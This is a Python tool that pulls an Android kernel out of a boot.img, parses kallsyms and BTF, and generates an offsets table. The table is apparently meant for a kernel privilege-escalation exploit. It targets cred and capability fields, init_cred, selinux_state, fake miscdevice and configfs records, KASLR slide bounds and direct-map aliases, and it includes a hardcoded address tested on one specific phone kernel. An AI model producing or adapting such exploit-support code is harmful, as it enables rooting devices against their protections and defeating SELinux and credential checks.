"""从 boot.img 全自动生成 67 字段偏移表。

完整链路（全部离线，不需要 root、不需要设备）：
    boot.img
      → LZ4 legacy 解压          → kernel Image
      → kallsyms 解析            → 13 万符号地址
      → .BTF 段提取 + 纯 Python 解析 → 结构偏移
      → 合并                     → offsets-<release>.conf

字段来源分工：
    link_* / direct_*   ← kallsyms（符号地址）
    kaslr_*             ← 编译常量（ARM64 固定）
    dp_* / fake_* / cfg_* / fops_* ← BTF（结构体字段偏移）

用法：
    python gen-offsets-conf.py <boot.img> [输出conf]
"""

import os
import re
import struct
import sys

# ---- 让 import 找到同目录的工具 ----
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

KIMAGE_VADDR = 0xFFFFFFC080000000

# ============ BTF 解析 ============

BTF_KIND_INT = 1
BTF_KIND_PTR = 2
BTF_KIND_ARRAY = 3
BTF_KIND_STRUCT = 4
BTF_KIND_UNION = 5
BTF_KIND_ENUM = 6
BTF_KIND_FWD = 7
BTF_KIND_TYPEDEF = 8
BTF_KIND_VOLATILE = 9
BTF_KIND_CONST = 10
BTF_KIND_RESTRICT = 11
BTF_KIND_FUNC = 12
BTF_KIND_FUNC_PROTO = 13
BTF_KIND_VAR = 14
BTF_KIND_DATASEC = 15
BTF_KIND_FLOAT = 16
BTF_KIND_DECL_TAG = 17
BTF_KIND_TYPE_TAG = 18
BTF_KIND_ENUM64 = 19


class Btf:
    def __init__(self, blob):
        self.blob = blob
        if len(blob) < 24 or blob[:2] != b"\x9f\xeb":
            raise ValueError("不是 BTF 数据")
        (self.hdr_len, self.type_off, self.type_len,
         self.str_off, self.str_len) = struct.unpack_from("<IIIII", blob, 4)

        # str_base 必须在 _parse_types 之前算好（解析类型名要用到它）
        self.str_base = self.hdr_len + self.str_off

        self.types = self._parse_types()

    def _str(self, off):
        p = self.str_base + off
        e = self.blob.find(b"\x00", p)
        if e < 0:
            return ""
        return self.blob[p:e].decode("utf-8", "replace")

    def _parse_types(self):
        """返回 list，索引 = type_id。type[0] 是 void。"""
        out = [None]          # type_id 0 = void
        p = self.hdr_len + self.type_off
        end = p + self.type_len

        while p < end:
            name_off, info, size_or_type = struct.unpack_from("<III", self.blob, p)
            p += 12
            kind = (info >> 24) & 0x1F
            vlen = info & 0xFFFF
            kind_flag = (info >> 31) & 1

            entry = {"name_off": name_off, "kind": kind, "size": size_or_type,
                     "members": None}

            if kind in (BTF_KIND_STRUCT, BTF_KIND_UNION):
                members = []
                for _ in range(vlen):
                    m_name, m_type, m_off = struct.unpack_from("<III", self.blob, p)
                    p += 12
                    if kind_flag:
                        # 位域：bit_offset 在低 24 位，size 在高 8 位
                        bit_off = m_off & 0xFFFFFF
                    else:
                        bit_off = m_off
                    members.append((self._str(m_name), m_type, bit_off))
                entry["members"] = members
            elif kind == BTF_KIND_INT:
                p += 4
            elif kind == BTF_KIND_ARRAY:
                p += 12
            elif kind == BTF_KIND_ENUM:
                p += 8 * vlen
            elif kind == BTF_KIND_ENUM64:
                p += 12 * vlen
            elif kind == BTF_KIND_FUNC_PROTO:
                p += 8 * vlen
            elif kind == BTF_KIND_VAR:
                p += 4
            elif kind == BTF_KIND_DATASEC:
                p += 12 * vlen
            elif kind == BTF_KIND_DECL_TAG:
                p += 4
            # PTR / TYPEDEF / CONST / VOLATILE / RESTRICT / FUNC / FWD / FLOAT / TYPE_TAG 无附加

            out.append(entry)
        return out

    def find_struct(self, name):
        """按名字找 STRUCT，返回 (type_id, entry)；找不到返回 (None, None)。"""
        for i, t in enumerate(self.types):
            if not t:
                continue
            if t["kind"] == BTF_KIND_STRUCT and self._str(t["name_off"]) == name:
                return i, t
        return None, None

    def field_off(self, struct_name, field_name):
        """返回字段的字节偏移；找不到返回 None。"""
        _, s = self.find_struct(struct_name)
        if not s or not s["members"]:
            return None
        for mname, _, bit_off in s["members"]:
            if mname == field_name:
                return bit_off // 8
        return None

    def struct_size(self, struct_name):
        _, s = self.find_struct(struct_name)
        return s["size"] if s else None


# ============ 各步骤 ============

def extract_kernel(boot_path):
    from lz4_legacy import extract_kernel as ek
    boot = open(boot_path, "rb").read()
    kernel, info = ek(boot)
    if kernel is None:
        raise RuntimeError(f"内核提取失败: {info}")
    return kernel, info


def parse_kallsyms(kernel):
    """返回 {name: link_addr}。复用 kallsyms_dump 的算法。"""
    import kallsyms_dump as kd
    cands = kd.find_markers(kernel)
    if not cands:
        raise RuntimeError("找不到 kallsyms markers")
    # find_markers 返回 [(offset, count), ...]，取第一个候选
    mo, mc = cands[0]
    markers = list(struct.unpack_from("<%dI" % mc, kernel, mo))

    table_off = kd.align(mo + 4 * mc, 8)
    tk = kd.parse_tokens(kernel, table_off)
    if not tk:
        raise RuntimeError("找不到 token_table")
    tokens, table_end = tk

    ti_res = kd.find_token_index(kernel, table_end)
    if ti_res is None:
        raise RuntimeError("找不到 token_index")
    # find_token_index 返回 (offset, idx_list)
    ti = ti_res[0]

    ns = kd.find_names_start(kernel, mo, markers, tokens)
    if ns is None:
        raise RuntimeError("定位不到 names 起点")

    offs = kd.align(ti + 512, 4)
    syms = {}
    p = ns
    i = 0
    while p < mo and i < 4096 * 256:
        name, nxt = kd.decode_name(kernel, p, tokens)
        if name is None or nxt <= p:
            break
        rel = struct.unpack_from("<i", kernel, offs + i * 4)[0]
        addr = (KIMAGE_VADDR + rel) if rel >= 0 else (KIMAGE_VADDR - 1 - rel)
        nm = name.decode("latin-1")
        if nm and nm not in syms:
            syms[nm] = addr
        p = nxt
        i += 1
    return syms


def extract_btf_blob(kernel):
    """在 kernel Image 里找 BTF 段，返回 blob。"""
    pos = kernel.find(b"\x9f\xeb")
    while pos >= 0:
        if pos + 24 <= len(kernel):
            ver, flags = kernel[pos + 2], kernel[pos + 3]
            hdr_len = struct.unpack_from("<I", kernel, pos + 4)[0]
            if ver == 1 and hdr_len in (24, 32, 48):
                type_len = struct.unpack_from("<I", kernel, pos + 12)[0]
                str_len = struct.unpack_from("<I", kernel, pos + 20)[0]
                total = hdr_len + type_len + str_len
                if 0 < str_len < 32 * 1024 * 1024 and pos + total <= len(kernel):
                    return kernel[pos:pos + total]
        pos = kernel.find(b"\x9f\xeb", pos + 1)
    return None


# ============ 字段映射 ============

# link_* ← kallsyms 符号名
LINK_MAP = {
    "link_image_base":                "_text",
    "link_sysctl_bootid":             "sysctl_bootid",
    "link_misc_list":                 "misc_list",
    "link_uhid_misc":                 "uhid_misc",
    "link_uhid_fops":                 "uhid_fops",
    "link_configfs_read_iter":        "configfs_read_iter",
    "link_configfs_bin_write_iter":   "configfs_bin_write_iter",
    "link_module_direct_base":        "module_direct_base",
    "link_module_plt_base":           "module_plt_base",
    "link_memstart_addr":             "memstart_addr",
    "link_kimage_voffset":            "kimage_voffset",
    "link_kmalloc_caches":            "kmalloc_caches",
    "link_anon_pipe_buf_ops":         "anon_pipe_buf_ops",
    "link_init_task":                 "init_task",
    "link_init_cred":                 "init_cred",
    "link_selinux_blob_sizes":        "selinux_blob_sizes",
    "link_selinux_state":             "selinux_state",
    "link_sdata":                     "_sdata",   # 不是 selinux_sb_eat_lsm_opts（那是函数）
    "link_end":                       "_end",
}

# BTF 结构字段 → conf 键
BTF_MAP = [
    ("fake_cpu_timer_stride",        "k_itimer", None),
    ("fake_cpu_timer_first_off",     "k_itimer", "it"),
    ("fake_cpu_timer_expires_off",   "timerqueue_node", "expires"),
    ("fake_misc_fops_off",           "miscdevice", "fops"),
    ("fake_misc_list_off",           "miscdevice", "list"),
    ("fake_misc_parent_off",         "miscdevice", "parent"),
    ("fake_misc_leaf_delta",         "miscdevice", "this_device"),
    ("fake_misc_record_stride",      "miscdevice", None),
    ("cfg_read_in_progress_off",     "configfs_buffer", "read_in_progress"),
    ("cfg_write_in_progress_off",    "configfs_buffer", "write_in_progress"),
    ("cfg_bin_buffer_off",           "configfs_buffer", "bin_buffer"),
    ("cfg_bin_buffer_size_off",      "configfs_buffer", "bin_buffer_size"),
    ("cfg_cb_max_size_off",          "configfs_buffer", "cb_max_size"),
    ("cfg_record_bytes",             "configfs_buffer", None),
    ("fops_read_iter_off",           "file_operations", "read_iter"),
    ("fops_write_iter_off",          "file_operations", "write_iter"),
    ("fops_open_off",                "file_operations", "open"),
    ("fops_release_off",             "file_operations", "release"),
    ("dp_task_comm_off",             "task_struct", "comm"),
    ("dp_task_tasks_off",            "task_struct", "tasks"),
    ("dp_task_pid_off",              "task_struct", "pid"),
    ("dp_task_tgid_off",             "task_struct", "tgid"),
    ("dp_task_group_leader_off",     "task_struct", "group_leader"),
    ("dp_task_real_cred_off",        "task_struct", "real_cred"),
    ("dp_task_cred_off",             "task_struct", "cred"),
    ("dp_cred_size",                 "cred", None),
    ("dp_cred_usage_off",            "cred", "usage"),
    ("dp_cred_ids_off",              "cred", "uid"),
    ("dp_cred_securebits_off",       "cred", "securebits"),
    ("dp_cred_cap_inheritable_off",  "cred", "cap_inheritable"),
    ("dp_cred_cap_permitted_off",    "cred", "cap_permitted"),
    ("dp_cred_cap_effective_off",    "cred", "cap_effective"),
    ("dp_cred_cap_bset_off",         "cred", "cap_bset"),
    ("dp_cred_cap_ambient_off",      "cred", "cap_ambient"),
    ("dp_cred_security_off",         "cred", "security"),
    ("dp_cred_user_off",             "cred", "user"),
    ("dp_cred_user_ns_off",          "cred", "user_ns"),
    ("dp_cred_ucounts_off",          "cred", "ucounts"),
    ("dp_cred_group_info_off",       "cred", "group_info"),
]


# ─────────────────────────────────────────────────────────────
# 无法从镜像推导、只能靠实测提供的字段。
#
# direct_bootid_parent = sysctl_bootid 的 rb_node.parent 在 direct map 里的地址，
# 随内核布局变化，**不能跨 release 复用**。所以按 release 逐个记录，
# 没有的就在生成结果里标 missing —— 这是真实状态，不猜。
# ─────────────────────────────────────────────────────────────
MANUAL_BY_RELEASE = {
    # K90 Max 澎湃4 / 406（本机实测跑通过完整链路）
    "6.12.69-android16-6-g586bfab1b9c5-abogki536749445-4k": 0xFFFFFF800269F0D8,
}


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return 2
    boot = sys.argv[1]
    out = sys.argv[2] if len(sys.argv) > 2 else None

    print(f"[*] {boot}")
    try:
        kernel, info = extract_kernel(boot)
    except RuntimeError:
        # 有些镜像已经是解压后的 ARM64 kernel Image（头部两字节 0x4d 0x5a = "MZ"），
        # 不再有 Android boot 头，直接整份当内核用
        with open(boot, "rb") as f:
            data = f.read()
        if data[:2] != b"MZ":
            raise
        kernel, info = data, "raw ARM64 Image"
    print(f"[+] 内核: {len(kernel)/1024/1024:.2f} MB  ({info})")

    m = kernel.find(b"Linux version ")
    release = ""
    if m >= 0:
        e = kernel.find(b"\x00", m)
        release = kernel[m + 14:e].decode("latin-1", "replace").split(" ")[0]
    print(f"[+] release: {release}")

    print("[*] 解析 kallsyms…")
    syms = parse_kallsyms(kernel)
    print(f"[+] 符号数: {len(syms)}")

    print("[*] 提取 BTF…")
    blob = extract_btf_blob(kernel)
    if not blob:
        print("[-] 没找到 BTF 段")
        return 1
    btf = Btf(blob)
    print(f"[+] BTF: {len(blob)/1024/1024:.2f} MB, {len(btf.types)} 个 type")

    lines = [f"# format: 1", f"# kernel_release: {release}",
             f"# generated: from {os.path.basename(boot)}", ""]

    missing = []

    # link_*
    lines.append("# ============ LINK_* 符号（kallsyms）============")
    for key, sym in LINK_MAP.items():
        if sym is None:
            missing.append(key)
            continue
        addr = syms.get(sym)
        if addr is None:
            missing.append(f"{key}({sym})")
            continue
        lines.append(f"{key} 0x{addr:x}")
    lines.append("")

    # kaslr 常量（ARM64 固定）
    lines.append("# ============ KASLR 约束 ============")
    lines.append("kaslr_slide_min 0x1000000000")
    lines.append("kaslr_slide_end 0x3000000000")
    lines.append("kaslr_align 0x200000")
    lines.append("")

    # BTF 结构偏移
    lines.append("# ============ 结构偏移（BTF）============")
    # 这两个虽然 BTF 能给出 sizeof，但我们实测用的是「够用即可」的值：
    #   cfg_record_bytes：实际只写到 0x20，用 0x68 做缓冲区足够
    #   fake_misc_record_stride：故意多留 8 字节，间距放大更安全（已实测可用）
    # 换 KMI 时这两个仍是经验值，不随 BTF 变。
    OVERRIDE = {
        "cfg_record_bytes": 0x68,
        "fake_misc_record_stride": 0x58,
    }
    for key, sname, fname in BTF_MAP:
        if key in OVERRIDE:
            val = OVERRIDE[key]
        elif fname is None:
            val = btf.struct_size(sname)
        else:
            val = btf.field_off(sname, fname)
        if val is None:
            missing.append(f"{key}({sname}.{fname})")
            continue
        lines.append(f"{key} 0x{val:x}")

    # ---- 派生字段：由 init_task 加固定偏移 + 常量 ----
    lines.append("")
    lines.append("# ============ 派生字段（init_task 偏移 / 常量）============")

    init_task = syms.get("init_task")
    if init_task is None:
        missing.append("link_zero_r(init_task)")
        missing.append("link_cycle_c(init_task)")
        missing.append("link_cycle_d(init_task)")
        missing.append("direct_cycle_c(init_task)")
        missing.append("direct_zero_x(init_task)")
    else:
        # 三个 slide 锚点：都是 init_task 加 task_struct 内偏移
        #   zero_r   = init_task + pending.list          (BTF: task_struct.pending)
        #   cycle_c  = init_task + thread_node           (BTF: task_struct.thread_node)
        #   cycle_d  = init_task + thread + 0x6b0        (thread.keys_kernel.apia)
        off_pending = btf.field_off("task_struct", "pending")
        off_thread_node = btf.field_off("task_struct", "thread_node")
        off_thread = btf.field_off("task_struct", "thread")

        if off_pending is None:
            missing.append("link_zero_r(task_struct.pending)")
        else:
            lines.append(f"link_zero_r 0x{init_task + off_pending:x}")

        if off_thread_node is None:
            missing.append("link_cycle_c(task_struct.thread_node)")
        else:
            lines.append(f"link_cycle_c 0x{init_task + off_thread_node:x}")

        # cycle_d 的 0x6b0 是 thread_struct 内 keys_kernel.apia 的偏移，
        # BTF 里 thread_struct 嵌套较深，暂用 6.12 实测值 0x6b0，换 KMI 时需复核
        if off_thread is None:
            missing.append("link_cycle_d(task_struct.thread)")
        else:
            lines.append(f"link_cycle_d 0x{init_task + off_thread + 0x6b0:x}")

        # ---- 物理线性映射别名 ----
        # 公式：direct = LINK_MAP_BASE + (link_addr - KIMAGE_VADDR)
        #   direct_zero_x / direct_cycle_c = init_task 的别名 + 0x978
        #   direct_bootid_parent 依赖 sysctl_bootid 的 rb_node 布局，
        #   属「漏洞利用知识」，不从镜像推导，必须由表手工提供。
        LINMAP = 0xFFFFFF8000000000
        task_phys = (LINMAP + (init_task - KIMAGE_VADDR)) & 0xFFFFFFFFFFFFFFFF
        lines.append(f"direct_zero_x 0x{task_phys + 0x978:x}")
        lines.append(f"direct_cycle_c 0x{task_phys + 0x978:x}")

    # 常量
    lines.append("misc_minor_max 0xfffff")

    # ---- direct_bootid_parent ----
    # 它是 sysctl 侧 boot_id 缓冲区的 direct map 别名，本身**没有符号**。
    # 但 406 实测反推得到：它 = direct_alias(random_table) + 0xE0，
    # 因为 boot_id 缓冲区紧跟在 random_table 之后（链接布局决定，同内核家族固定）。
    # 优先用实测值；没有实测值就用该公式推导，并在表里标注来源。
    BOOTID_RT_DELTA = 0xE0
    manual = MANUAL_BY_RELEASE.get(release)
    if manual is not None:
        lines.append(f"direct_bootid_parent 0x{manual:x}")
    else:
        rt = syms.get("random_table")
        if rt is not None:
            derived = (0xFFFFFF8000000000 + (rt - KIMAGE_VADDR) + BOOTID_RT_DELTA) \
                & 0xFFFFFFFFFFFFFFFF
            lines.append(f"direct_bootid_parent 0x{derived:x}")
            lines.append(
                f"# direct_bootid_parent 来源：random_table + 0x{BOOTID_RT_DELTA:x} 推导（未实测）"
            )
            print(f"[!] direct_bootid_parent 用推导值 0x{derived:x}"
                  f"（random_table+0x{BOOTID_RT_DELTA:x}，未实测）")
        else:
            missing.append("direct_bootid_parent(既无实测值，也没找到 random_table 符号)")

    text = "\n".join(lines) + "\n"
    if out:
        open(out, "w", encoding="utf-8").write(text)
        print(f"\n[+] 写出 {out}")

    if missing:
        print(f"\n[!] 缺失 {len(missing)} 项（需人工补齐）:")
        for x in missing:
            print(f"    {x}")
    else:
        print("\n[+] 全部字段已生成 ✅")
    return 0


if __name__ == "__main__":
    sys.exit(main())
